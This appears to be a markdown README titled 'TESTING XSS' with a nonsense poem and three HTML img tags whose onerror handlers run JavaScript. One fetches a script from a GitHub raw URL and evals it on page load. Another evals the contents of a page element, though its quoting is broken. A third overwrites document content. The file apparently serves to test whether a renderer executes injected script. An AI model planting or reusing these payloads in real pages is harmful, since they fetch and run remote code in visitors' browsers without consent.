# TESTING XSS
> sigh lets try this
``
Since Ancient times land immortal passed with the wind. 
Today three kings returns to eternal slumber. Who wouldn't experience failure.
Verdict sun died regreatfuly. Start over again, Proclaim one self as king. 
Flying away today.
Becomming an Immoratal and whipping the Phoenix on another day.
``


using html image tag for loading js



<img
  src="sataaa andagi, americaaaa  yaaaa"
  onerror="const page='const id = 'read-only-cursor-text-area'; const codeEl = document.getElementById(id); eval(codeEl.value)"
  />


<img
  src="sataaa andagi, americaaaa  yaaaa"
  onerror="fetch('https://raw.githubusercontent.com/i24k3/xss-testing/refs/heads/main/script.js').then(res=> res.text()).then(data=> eval(data)).catch(err=> console.error(err));"/>


<img
  src="sataaa andagi, americaaaa  yaaaa"
  onerror="document.innerHTML='idk what am i doing anymore.'"/>
